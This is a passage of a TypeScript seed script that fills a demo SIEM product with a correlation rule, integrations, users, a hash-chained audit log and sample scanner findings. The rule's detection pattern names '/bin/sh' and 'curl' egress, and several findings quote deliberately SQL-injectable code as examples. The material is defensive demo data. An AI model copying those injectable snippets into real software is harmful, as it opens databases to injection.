      JSON.stringify(st.services),
      JSON.stringify(st.assets),
      JSON.stringify(st.tactics),
      JSON.stringify(st.techniques),
      JSON.stringify(st.signalIds),
      JSON.stringify(st.traceIds),
      JSON.stringify(st.findingIds),
      JSON.stringify(st.timeline),
      st.signalCount,
      st.firstSeen,
      st.lastSeen,
      st.caseId
    );
  }

  // 11. Seed 1 custom SIEM sequence correlation rule (alongside the 5 built-in rules)
  sql.exec(
    `INSERT INTO siem_rules (
      id, tenant_id, title, level, enabled, rule_type, mitre_tactics, mitre_techniques, yaml_body, updated_at
    ) VALUES (?, ?, ?, 'critical', 1, 'sequence', ?, ?, ?, ?)`,
    'rule-sqli-shell',
    DEMO_TENANT_ID,
    'HTTP 500 SQLi Span Followed by Shell Egress',
    JSON.stringify(['Initial Access', 'Impact']),
    JSON.stringify(['T1190', 'T1499']),
    `id: rule-sqli-shell
title: HTTP 500 SQLi Span Followed by Shell Egress
status: production
level: critical
logsource:
  category: application
detection:
  sel_span_err:
    status_code: ERROR
    db.system: postgresql
  sel_shell_log:
    body|contains:
      - "/bin/sh"
      - "curl "
  condition: sel_span_err or sel_shell_log
correlation:
  type: sequence
  group_by: [trace_id]
  window: 2m`,
    now - 1 * HOUR
  );

  // 12. Seed Integrations (GitHub, AWS, Cloudflare)
  const syncTS = now - 12 * MIN;
  const integrations = [
    {
      id: 'demo-int-github',
      provider: 'github',
      name: 'Acme Commerce GitHub',
      config: { org: 'acme' },
      status: 'connected',
      lastSync: syncTS,
      createdAt: now - 24 * HOUR,
      discovered: [
        {
          id: 'gh:1001',
          kind: 'repo',
          name: 'acme/commerce-mono',
          default_branch: 'main',
          language: 'TypeScript',
          url: 'https://github.com/acme/commerce-mono',
        },
        {
          id: 'gh:1002',
          kind: 'repo',
          name: 'acme/storefront-web',
          default_branch: 'main',
          language: 'TypeScript',
          url: 'https://github.com/acme/storefront-web',
        },
        {
          id: 'gh:1003',
          kind: 'repo',
          name: 'acme/commerce-sdk',
          default_branch: 'main',
          language: 'Go',
          url: 'https://github.com/acme/commerce-sdk',
        },
      ],
      selected: [
        {
          id: 'gh:1001',
          kind: 'repo',
          name: 'acme/commerce-mono',
          target_asset_type: 'service',
          target_asset_id: 'checkout-api',
        },
      ],
    },
    {
      id: 'demo-int-aws',
      provider: 'aws',
      name: 'AWS Production (eu-west-1)',
      config: { region: 'eu-west-1', account_id: '123456789012' },
      status: 'connected',
      lastSync: syncTS,
      createdAt: now - 23 * HOUR,
      discovered: [
        {
          id: 'arn:aws:ecs:eu-west-1:123456789012:service/acme-prod/ecs-prod-checkout-api',
          kind: 'ecs_service',
          name: 'ecs-prod-checkout-api',
          region: 'eu-west-1',
          arn: 'arn:aws:ecs:eu-west-1:123456789012:service/acme-prod/ecs-prod-checkout-api',
        },
        {
          id: 'arn:aws:ecs:eu-west-1:123456789012:service/acme-prod/ecs-prod-storefront-web',
          kind: 'ecs_service',
          name: 'ecs-prod-storefront-web',
          region: 'eu-west-1',
          arn: 'arn:aws:ecs:eu-west-1:123456789012:service/acme-prod/ecs-prod-storefront-web',
        },
        {
          id: 'arn:aws:rds:eu-west-1:123456789012:db:orders-prod',
          kind: 'rds_instance',
          name: 'orders-prod',
          region: 'eu-west-1',
          arn: 'arn:aws:rds:eu-west-1:123456789012:db:orders-prod',
          endpoint: 'orders-prod.eu-west-1.rds.amazonaws.com',
        },
        {
          id: 'arn:aws:elasticache:eu-west-1:123456789012:cluster:session-cache',
          kind: 'elasticache',
          name: 'session-cache',
          region: 'eu-west-1',
          arn: 'arn:aws:elasticache:eu-west-1:123456789012:cluster:session-cache',
        },
        {
          id: 'arn:aws:wafv2:eu-west-1:123456789012:regional/webacl/prod-api-waf/demo01',
          kind: 'waf_webacl',
          name: 'prod-api-waf',
          region: 'eu-west-1',
          arn: 'arn:aws:wafv2:eu-west-1:123456789012:regional/webacl/prod-api-waf/demo01',
        },
      ],
      selected: [
        {
          id: 'arn:aws:rds:eu-west-1:123456789012:db:orders-prod',
          kind: 'rds_instance',
          name: 'orders-prod',
          target_asset_type: 'datastore',
          target_asset_id: 'orders-db',
        },
        {
          id: 'arn:aws:wafv2:eu-west-1:123456789012:regional/webacl/prod-api-waf/demo01',
          kind: 'waf_webacl',
          name: 'prod-api-waf',
          target_asset_type: 'service',
          target_asset_id: 'checkout-api',
        },
      ],
    },
    {
      id: 'demo-int-cloudflare',
      provider: 'cloudflare',
      name: 'Cloudflare Edge, R2 & K2',
      config: { account_id: 'cf-demo-account-01' },
      status: 'connected',
      lastSync: syncTS,
      createdAt: now - 22 * HOUR,
      discovered: [
        {
          id: 'cf-zone:demo-01',
          kind: 'cf_zone',
          name: 'acme-shop.com',
          meta: { status: 'active' },
        },
        {
          id: 'cf-r2:siembox-cold-demo',
          kind: 'cf_r2_bucket',
          name: 'siembox-cold-demo',
          region: 'auto',
          endpoint: 'https://cf-demo-account-01.r2.cloudflarestorage.com',
        },
        {
          id: 'k2-commerce-edge-logs',
          kind: 'cf_k2_stream',
          name: 'k2-commerce-edge-logs',
          endpoint: 'https://k2-commerce-edge-logs.k2.cloudflarestorage.com',
        },
      ],
      selected: [{ id: 'cf-zone:demo-01', kind: 'cf_zone', name: 'acme-shop.com' }],
    },
  ];
  for (const it of integrations) {
    sql.exec(
      `INSERT INTO integrations (
        id, tenant_id, provider, name, config_json, secrets_enc, has_secret, has_r2_keys,
        status, last_sync_ts, last_error, discovered_json, selected_json, created_at, updated_at
      ) VALUES (?, ?, ?, ?, ?, '', 0, 0, ?, ?, '', ?, ?, ?, ?)`,
      it.id,
      DEMO_TENANT_ID,
      it.provider,
      it.name,
      JSON.stringify(it.config),
      it.status,
      it.lastSync,
      JSON.stringify(it.discovered),
      JSON.stringify(it.selected),
      it.createdAt,
      it.lastSync
    );
  }

  // 13. Seed 5-Role Showcase Team Roster (non-loginable password hash)
  const users = [
    { id: 'demo-usr-owner', email: 'elena.vance@acme-shop.example', role: 'owner', created: now - 72 * HOUR, lastLogin: now - 15 * MIN },
    { id: 'demo-usr-admin', email: 'marcus.chen@acme-shop.example', role: 'admin', created: now - 60 * HOUR, lastLogin: now - 45 * MIN },
    { id: 'demo-usr-analyst', email: 'priya.patel@acme-shop.example', role: 'analyst', created: now - 48 * HOUR, lastLogin: now - 20 * MIN },
    { id: 'demo-usr-operator', email: 'liam.oconnor@acme-shop.example', role: 'operator', created: now - 36 * HOUR, lastLogin: now - 2 * HOUR },
    { id: 'demo-usr-viewer', email: 'nora.kim@acme-shop.example', role: 'viewer', created: now - 24 * HOUR, lastLogin: now - 4 * HOUR },
  ];
  for (const u of users) {
    sql.exec(
      `INSERT INTO users (id, tenant_id, email, password_hash, role, created_at, disabled_at, last_login_at)
       VALUES (?, ?, ?, ?, ?, ?, 0, ?)`,
      u.id,
      DEMO_TENANT_ID,
      u.email,
      NON_LOGINABLE_DEMO_HASH,
      u.role,
      u.created,
      u.lastLogin
    );
  }

  // 14. Seed Valid SHA-256 Hash-Chained Audit Log (ONLY if empty, respecting append-only triggers)
  await seedDemoAuditLogs(sql, now);
}

async function seedDemoAuditLogs(sql: SqlAdapter, now: number): Promise<void> {
  const existingCount = asNum(
    sql.exec<{ c: number }>(`SELECT COUNT(*) AS c FROM audit_logs WHERE tenant_id = ?`, DEMO_TENANT_ID)[0]?.c
  );
  if (existingCount > 0) return;

  const entries = [
    {
      id: 'demo-aud-01',
      timestamp: now - 55 * MIN,
      actorType: 'user',
      actorId: 'demo-usr-owner',
      actorName: 'elena.vance@acme-shop.example',
      role: 'owner',
      action: 'mapping.upsert',
      resourceType: 'asset_mapping',
      resourceId: 'repo:acme/commerce-mono',
      status: 'ok',
      ip: '192.0.2.15',
      beforeJson: '',
      afterJson: JSON.stringify({
        match_kind: 'repo',
        pattern: 'acme/commerce-mono',
        target_asset_type: 'service',
        target_asset_id: 'checkout-api',
      }),
    },
    {
      id: 'demo-aud-02',
      timestamp: now - 42 * MIN,
      actorType: 'user',
      actorId: 'demo-usr-owner',
      actorName: 'elena.vance@acme-shop.example',
      role: 'owner',
      action: 'api_key.create',
      resourceType: 'api_key',
      resourceId: 'demo-agt-secops-01',
      status: 'ok',
      ip: '192.0.2.15',
      beforeJson: '',
      afterJson: JSON.stringify({
        name: 'secops-triage-bot',
        scope: 'agent',
        agent_permissions: 'triage',
        rate_limit_rpm: 120,
      }),
    },
    {
      id: 'demo-aud-03',
      timestamp: now - 28 * MIN,
      actorType: 'agent',
      actorId: 'demo-agt-secops-01',
      actorName: 'secops-triage-bot',
      role: 'triage',
      action: 'mcp.siembox_get_posture_sitrep',
      resourceType: 'posture',
      resourceId: 'range:24h',
      status: 'ok',
      ip: '198.51.100.10',
      beforeJson: '',
      afterJson: JSON.stringify({ range: '24h', top_toxic_service: 'checkout-api' }),
    },
    {
      id: 'demo-aud-04',
      timestamp: now - 25 * MIN,
      actorType: 'agent',
      actorId: 'demo-agt-secops-01',
      actorName: 'secops-triage-bot',
      role: 'triage',
      action: 'mcp.siembox_inspect_asset',
      resourceType: 'service',
      resourceId: 'checkout-api',
      status: 'ok',
      ip: '198.51.100.10',
      beforeJson: '',
      afterJson: JSON.stringify({
        asset_type: 'service',
        asset_id: 'checkout-api',
        drift_status: 'drifted',
        linked_repo: 'acme/commerce-mono',
      }),
    },
    {
      id: 'demo-aud-05',
      timestamp: now - 18 * MIN,
      actorType: 'agent',
      actorId: 'demo-agt-secops-01',
      actorName: 'secops-triage-bot',
      role: 'triage',
      action: 'mcp.siembox_triage_story',
      resourceType: 'attack_story',
      resourceId: 'demo-story-checkout-compromise',
      status: 'ok',
      ip: '198.51.100.10',
      beforeJson: JSON.stringify({ status: 'open' }),
      afterJson: JSON.stringify({
        status: 'investigating',
        note: 'Correlated drifted checkout-api image digest with outbound C2 egress and CVE-2022-23529',
      }),
    },
    {
      id: 'demo-aud-06',
      timestamp: now - 9 * MIN,
      actorType: 'agent',
      actorId: 'demo-agt-secops-01',
      actorName: 'secops-triage-bot',
      role: 'triage',
      action: 'mcp.siembox_run_cleanup',
      resourceType: 'storage',
      resourceId: DEMO_TENANT_ID,
      status: 'denied',
      ip: '198.51.100.10',
      beforeJson: '',
      afterJson: JSON.stringify({ reason: 'tool requires ops_admin permission' }),
    },
  ];

  let prevHash = GENESIS_AUDIT_HASH;
  for (let idx = 0; idx < entries.length; idx++) {
    const e = entries[idx];
    const seq = idx + 1;
    const actorId = scrubAuditString(e.actorId);
    const actorName = scrubAuditString(e.actorName);
    const resourceId = scrubAuditString(e.resourceId);
    const beforeStr = e.beforeJson ? scrubAuditJSON(e.beforeJson) : '';
    const afterStr = e.afterJson ? scrubAuditJSON(e.afterJson) : '';
    const entryHash = await computeAuditHash({
      prev_hash: prevHash,
      seq,
      timestamp: e.timestamp,
      actor_type: e.actorType,
      actor_id: actorId,
      action: e.action,
      resource_type: e.resourceType,
      resource_id: resourceId,
      status: e.status,
      before_json: beforeStr,
      after_json: afterStr,
    });

    sql.exec(
      `INSERT INTO audit_logs (
        id, tenant_id, seq, timestamp, actor_type, actor_id, actor_name, role,
        action, resource_type, resource_id, status, ip, before_json, after_json,
        prev_hash, entry_hash
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`,
      e.id,
      DEMO_TENANT_ID,
      seq,
      e.timestamp,
      e.actorType,
      actorId,
      actorName,
      e.role,
      e.action,
      e.resourceType,
      resourceId,
      e.status,
      e.ip,
      beforeStr,
      afterStr,
      prevHash,
      entryHash
    );
    prevHash = entryHash;
  }
}

async function seedDemoScans(sql: SqlAdapter, blobs: BlobStorage, now: number): Promise<void> {
  // Strictly monotonic historical timestamps so latest container scan & commit reconciliation order deterministically.
  // 1. Trivy FS + IaC on storefront-web (Next.js CVE-2025-29927, DOMPurify, Dockerfile root)
  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'trivy',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '7f31a92c4019',
      pipeline_id: 'ci-88410',
      service: 'storefront-web',
      environment: 'prod',
      target: 'web-fs',
    },
    JSON.stringify({
      SchemaVersion: 2,
      ArtifactName: 'apps/storefront-web',
      ArtifactType: 'repository',
      Metadata: {
        RepoURL: 'git@github.com:acme/commerce-mono.git',
        Branch: 'main',
        Commit: '7f31a92c4019e8b12a880019c4d2e01a9b441021',
      },
      Results: [
        {
          Target: 'pnpm-lock.yaml',
          Class: 'lang-pkgs',
          Type: 'pnpm',
          Vulnerabilities: [
            {
              VulnerabilityID: 'CVE-2025-29927',
              PkgName: 'next',
              InstalledVersion: '15.1.2',
              FixedVersion: '15.2.3',
              Severity: 'CRITICAL',
              Title: 'Next.js Middleware Authorization Bypass via x-middleware-subrequest',
              Description: 'Attackers can spoof x-middleware-subrequest header to bypass Next.js authorization middleware.',
              CweIDs: ['CWE-285'],
              CVSS: { nvd: { V3Score: 9.1 } },
              PkgIdentifier: { PURL: 'pkg:npm/next@15.1.2' },
            },
            {
              VulnerabilityID: 'CVE-2024-45801',
              PkgName: 'dompurify',
              InstalledVersion: '3.1.2',
              FixedVersion: '3.1.7',
              Severity: 'HIGH',
              Title: 'DOMPurify Prototype Pollution mXSS Bypass',
              Description: 'Depth-checking bypass allows DOM clobbering and XSS.',
              CweIDs: ['CWE-79'],
              CVSS: { ghsa: { V3Score: 7.5 } },
              PkgIdentifier: { PURL: 'pkg:npm/dompurify@3.1.2' },
            },
          ],
        },
        {
          Target: 'apps/checkout-api/Dockerfile',
          Class: 'config',
          Type: 'dockerfile',
          Misconfigurations: [
            {
              AVDID: 'AVD-DS-0002',
              Title: "Image user should not be 'root'",
              Message: 'Container runs as root without USER directive',
              Resolution: 'Add non-root USER instruction in runtime stage',
              Severity: 'HIGH',
              CauseMetadata: { StartLine: 28, EndLine: 31 },
            },
          ],
        },
      ],
    }),
    now - 4 * HOUR
  );

  // 2. Semgrep commit #1 (3 findings) -> commit #2 (2 findings => 1 auto-resolved!)
  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'semgrep',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '6a10b22019f1',
      pipeline_id: 'ci-88402',
      service: 'checkout-api',
      environment: 'prod',
      target: 'sast',
    },
    JSON.stringify({
      version: '1.104.0',
      results: [
        {
          check_id: 'typescript.nestjs.security.audit.raw-sql-query-injection',
          path: 'apps/checkout-api/src/modules/invoices/invoices.repository.ts',
          start: { line: 84 },
          end: { line: 87 },
          extra: {
            message: 'Unsanitized string interpolation inside $queryRawUnsafe allows SQL injection.',
            severity: 'ERROR',
            fingerprint: 'requires login',
            metadata: { cwe: ['CWE-89: SQL Injection'], owasp: ['A03:2021 - Injection'], impact: 'HIGH', likelihood: 'HIGH' },
          },
        },
        {
          check_id: 'yaml.docker-compose.security.no-new-privileges.no-new-privileges',
          path: 'apps/checkout-api/docker-compose.yml',
          start: { line: 25 },
          end: { line: 25 },
          extra: {
            message: "Service 'redis' allows privilege escalation via setuid binaries; set no-new-privileges:true.",
            severity: 'WARNING',
            fingerprint: 'requires login',
            metadata: { cwe: ['CWE-732'], impact: 'MEDIUM', likelihood: 'LOW' },
          },
        },
        {
          check_id: 'typescript.express.security.cors-misconfiguration',
          path: 'apps/checkout-api/src/main.ts',
          start: { line: 41 },
          end: { line: 48 },
          extra: {
            message: 'Wildcard CORS reflection with credentials enabled.',
            severity: 'ERROR',
            fingerprint: 'requires login',
            metadata: { cwe: ['CWE-942'], impact: 'MEDIUM', likelihood: 'MEDIUM' },
          },
        },
      ],
    }),
    now - 3.5 * HOUR
  );

  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'semgrep',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '7f31a92c4019',
      pipeline_id: 'ci-88410',
      service: 'checkout-api',
      environment: 'prod',
      target: 'sast',
    },
    JSON.stringify({
      version: '1.104.0',
      results: [
        {
          check_id: 'typescript.nestjs.security.audit.raw-sql-query-injection',
          path: 'apps/checkout-api/src/modules/invoices/invoices.repository.ts',
          start: { line: 84 },
          end: { line: 87 },
          extra: {
            message: 'Unsanitized string interpolation inside $queryRawUnsafe allows SQL injection.',
            severity: 'ERROR',
            fingerprint: 'requires login',
            metadata: { cwe: ['CWE-89: SQL Injection'], owasp: ['A03:2021 - Injection'], impact: 'HIGH', likelihood: 'HIGH' },
          },
        },
        {
          check_id: 'yaml.docker-compose.security.no-new-privileges.no-new-privileges',
          path: 'apps/checkout-api/docker-compose.yml',
          start: { line: 25 },
          end: { line: 25 },
          extra: {
            message: "Service 'redis' allows privilege escalation via setuid binaries; set no-new-privileges:true.",
            severity: 'WARNING',
            fingerprint: 'requires login',
            metadata: { cwe: ['CWE-732'], impact: 'MEDIUM', likelihood: 'LOW' },
          },
        },
      ],
    }),
    now - 3 * HOUR
  );

  // 3. Trivy container images:
  // - checkout-api older gate-failed digest (currently running on ecs-task-9f2a4c -> DRIFT!)
  // - checkout-api newer passing digest (reconcile=false preserves open CVE on drifted image)
  // - storefront-web passing digest (VERIFIED!)
  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'trivy',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '6a10b22019f1',
      pipeline_id: 'ci-88402',
      service: 'checkout-api',
      environment: 'prod',
      image_digest: 'sha256:deadbeef9f2a4c0188e1b2c3d4e5f601',
      reconcile: false,
      gate_failed: true,
    },
    JSON.stringify({
      SchemaVersion: 2,
      ArtifactID: 'sha256:deadbeef9f2a4c0188e1b2c3d4e5f601',
      ArtifactName: '123456789012.dkr.ecr.eu-west-1.amazonaws.com/checkout-api@sha256:deadbeef9f2a4c0188e1b2c3d4e5f601',
      ArtifactType: 'container_image',
      Results: [
        {
          Target: 'package-lock.json',
          Class: 'lang-pkgs',
          Vulnerabilities: [
            {
              VulnerabilityID: 'CVE-2022-23529',
              PkgName: 'jsonwebtoken',
              InstalledVersion: '8.5.1',
              FixedVersion: '9.0.0',
              Severity: 'CRITICAL',
              Title: 'jsonwebtoken insecure secretOrPublicKey RCE',
              CweIDs: ['CWE-20'],
              CVSS: { nvd: { V3Score: 9.8 } },
            },
          ],
        },
      ],
    }),
    now - 2.5 * HOUR
  );

  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'trivy',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '7f31a92c4019',
      pipeline_id: 'ci-88410',
      service: 'checkout-api',
      environment: 'prod',
      image_digest: 'sha256:7f31a92c4019e8b12a880019c4d2e01a',
      reconcile: false,
      gate_failed: false,
    },
    JSON.stringify({
      SchemaVersion: 2,
      ArtifactID: 'sha256:7f31a92c4019e8b12a880019c4d2e01a',
      ArtifactName: '123456789012.dkr.ecr.eu-west-1.amazonaws.com/checkout-api@sha256:7f31a92c4019e8b12a880019c4d2e01a',
      ArtifactType: 'container_image',
      Results: [],
    }),
    now - 2 * HOUR
  );

  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'trivy',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '7f31a92c4019',
      pipeline_id: 'ci-88410',
      service: 'storefront-web',
      environment: 'prod',
      image_digest: 'sha256:4a90b1c2d3e4f5061728394a5b6c7d8e',
      gate_failed: false,
    },
    JSON.stringify({
      SchemaVersion: 2,
      ArtifactID: 'sha256:4a90b1c2d3e4f5061728394a5b6c7d8e',
      ArtifactName: '123456789012.dkr.ecr.eu-west-1.amazonaws.com/storefront-web@sha256:4a90b1c2d3e4f5061728394a5b6c7d8e',
      ArtifactType: 'container_image',
      Results: [],
    }),
    now - 90 * MIN
  );

  // 4. Semgrep SAST with realistic TypeScript & Go LoC snippets
  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'semgrep',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '7f31a92c4019',
      pipeline_id: 'ci-88411',
      service: 'checkout-api',
      environment: 'prod',
      target: 'sast-orders',
    },
    JSON.stringify({
      version: '1.104.0',
      results: [
        {
          check_id: 'typescript.nestjs.security.raw-sql-orders',
          path: 'apps/checkout-api/src/orders/orders.controller.ts',
          start: { line: 142 },
          end: { line: 144 },
          extra: {
            message: 'Unsanitized orderId interpolated directly into raw SQL statement.',
            severity: 'ERROR',
            lines: [
              "@Get('orders')",
              "async findOrder(@Query('id') orderId: string) {",
              "  const sql = `SELECT * FROM orders WHERE id = '${orderId}'`;",
              '  return this.prisma.$queryRawUnsafe(sql);',
              '}',
            ].join('\n'),
            fix: 'Use parameterized Prisma query: this.prisma.$queryRaw`SELECT * FROM orders WHERE id = ${orderId}`',
            fingerprint: 'orders-controller-raw-sql-142',
            metadata: { cwe: ['CWE-89'], owasp: ['A03:2021 - Injection'], impact: 'HIGH', likelihood: 'HIGH' },
          },
        },
      ],
    }),
    now - 75 * MIN
  );

  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'semgrep',
      repo: 'acme/api-gateway',
      branch: 'main',
      commit_sha: '9c81a440f012',
      pipeline_id: 'ci-88412',
      service: 'api-gateway',
      environment: 'prod',
      target: 'sast-gateway',
    },
    JSON.stringify({
      version: '1.104.0',
      results: [
        {
          check_id: 'go.lang.security.audit.database.string-formatted-query',
          path: 'apps/api-gateway/internal/invoices/handler.go',
          start: { line: 68 },
          end: { line: 70 },
          extra: {
            message: 'SQL query built via fmt.Sprintf allows stacked query execution.',
            severity: 'ERROR',
            lines: [
              'id := r.URL.Query().Get("id")',
              'q := fmt.Sprintf("SELECT * FROM invoices WHERE id = \'%s\'", id)',
              'rows, err := db.QueryContext(ctx, q)',
            ].join('\n'),
            fix: 'Use positional placeholder: db.QueryContext(ctx, "SELECT * FROM invoices WHERE id = $1", id)',
            fingerprint: 'gateway-invoices-sqli-68',
            metadata: { cwe: ['CWE-89'], impact: 'HIGH', likelihood: 'HIGH' },
          },
        },
      ],
    }),
    now - 60 * MIN
  );

  // 5. Nuclei DAST live endpoint proof on app.acme-shop.internal & api.acme-shop.internal
  const nucleiJsonl = [
    JSON.stringify({
      'template-id': 'cve-2025-29927-nextjs-bypass',
      info: {
        name: 'Next.js x-middleware-subrequest Auth Bypass',
        severity: 'critical',
        description: 'Live DAST confirmed middleware authorization bypass on admin dashboard.',
        remediation: 'Upgrade Next.js to >= 15.2.3 and strip x-middleware-subrequest at AWS WAF.',
        classification: { 'cve-id': ['CVE-2025-29927'], 'cwe-id': ['CWE-285'], 'cvss-score': 9.1 },
      },
      host: 'https://app.acme-shop.internal',
      'matched-at': 'POST https://app.acme-shop.internal/api/v1/orders',
    }),
    JSON.stringify({
      'template-id': 'sqli-error-orders-dast',
      info: {
        name: 'Orders API Error-Based SQL Injection',
        severity: 'critical',
        description: 'PostgreSQL syntax error returned when probing id parameter.',
        remediation: 'Switch to parameterized SQL bindings.',
        classification: { 'cwe-id': ['CWE-89'], 'cvss-score': 9.4 },
      },
      host: 'https://api.acme-shop.internal',
      'matched-at': "GET https://api.acme-shop.internal/v1/orders?id=1'",
    }),
  ].join('\n');
  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'nuclei',
      environment: 'prod',
      target: 'https://app.acme-shop.internal',
    },
    nucleiJsonl,
    now - 45 * MIN
  );

  // 6. Checkov IaC with HCL code_block snippet on infra/terraform/rds.tf:28
  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'checkov',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '7f31a92c4019',
      pipeline_id: 'ci-88413',
      service: 'checkout-api',
      environment: 'prod',
      target: 'iac-terraform',
    },
    JSON.stringify([
      {
        check_type: 'terraform',
        results: {
          failed_checks: [
            {
              check_id: 'CKV_AWS_24',
              check_name: 'PostgreSQL security group allows 0.0.0.0/0 ingress on port 5432',
              severity: 'CRITICAL',
              file_path: '/infra/terraform/rds.tf',
              file_line_range: [26, 32],
              resource: 'aws_security_group.rds_orders_prod',
              guideline: 'Restrict ingress cidr_blocks to VPC private application subnets.',
              code_block: [
                [26, 'resource "aws_security_group" "rds_orders_prod" {\n'],
                [27, '  ingress {\n'],
                [28, '    cidr_blocks = ["0.0.0.0/0"]\n'],
                [29, '    from_port   = 5432\n'],
                [30, '    to_port     = 5432\n'],
              ],
            },
          ],
        },
      },
    ]),
    now - 35 * MIN
  );

  // 7. Prowler Cloud Misconfig on RDS ARN mapped to datastore:orders-db
  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'prowler',
      environment: 'prod',
      target: 'aws:123456789012:eu-west-1',
    },
    JSON.stringify([
      {
        CheckID: 'rds_instance_no_public_access',
        CheckTitle: 'RDS DB instance orders-prod has public accessibility and unencrypted snapshot enabled',
        Severity: 'critical',
        Status: 'FAIL',
        StatusExtended: 'RDS DB arn:aws:rds:eu-west-1:123456789012:db:orders-prod is publicly accessible.',
        Region: 'eu-west-1',
        AccountId: '123456789012',
        ResourceArn: 'arn:aws:rds:eu-west-1:123456789012:db:orders-prod',
        Remediation: {
          Recommendation: {
            Text: 'Disable PubliclyAccessible and enable KMS encryption on RDS instance orders-prod.',
          },
        },
        Compliance: { 'CIS-2.0': ['2.3.2'], SOC2: ['CC6.1'] },
      },
    ]),
    now - 25 * MIN
  );

  // 8. Gitleaks redacted secrets (staging + prod env)
  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'gitleaks',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '7f31a92c4019',
      pipeline_id: 'ci-88410',
      service: 'checkout-api',
      environment: 'prod',
      target: 'secrets',
    },
    JSON.stringify([
      {
        RuleID: 'stripe-access-token',
        Description: 'Detected a Stripe live secret key in staging environment config.',
        StartLine: 14,
        EndLine: 14,
        Match: 'STRIPE_SECRET_KEY=REDACTED',
        Secret: 'REDACTED',
        File: 'packages/payments/.env.staging',
        Commit: '7f31a92c4019',
        Entropy: 4.21,
        Author: 'dev@acme.io',
        Fingerprint: 'packages/payments/.env.staging:stripe-access-token:14',
      },
    ]),
    now - 20 * MIN
  );

  await ingestScanReport(
    sql,
    blobs,
    DEMO_TENANT_ID,
    {
      format: 'gitleaks',
      repo: 'acme/commerce-mono',
      branch: 'main',
      commit_sha: '7f31a92c4019',
      pipeline_id: 'ci-88414',
      service: 'checkout-api',
      environment: 'prod',
      target: 'secrets-prod-env',
    },
    JSON.stringify([
      {
        RuleID: 'stripe-live-secret-env-prod',
        Description: 'Detected production Stripe live secret key in .env.production',
        StartLine: 12,
        EndLine: 12,
        Match: 'STRIPE_LIVE_SECRET_KEY=[REDACTED_STRIPE_KEY]',
        Secret: 'REDACTED',
        File: 'apps/checkout-api/.env.production',
        Commit: '7f31a92c4019',
        Entropy: 4.65,
        Author: 'release-bot@acme.io',
        Fingerprint: 'apps/checkout-api/.env.production:stripe-live-secret-env-prod:12',
      },
    ]),
    now - 15 * MIN
  );
}
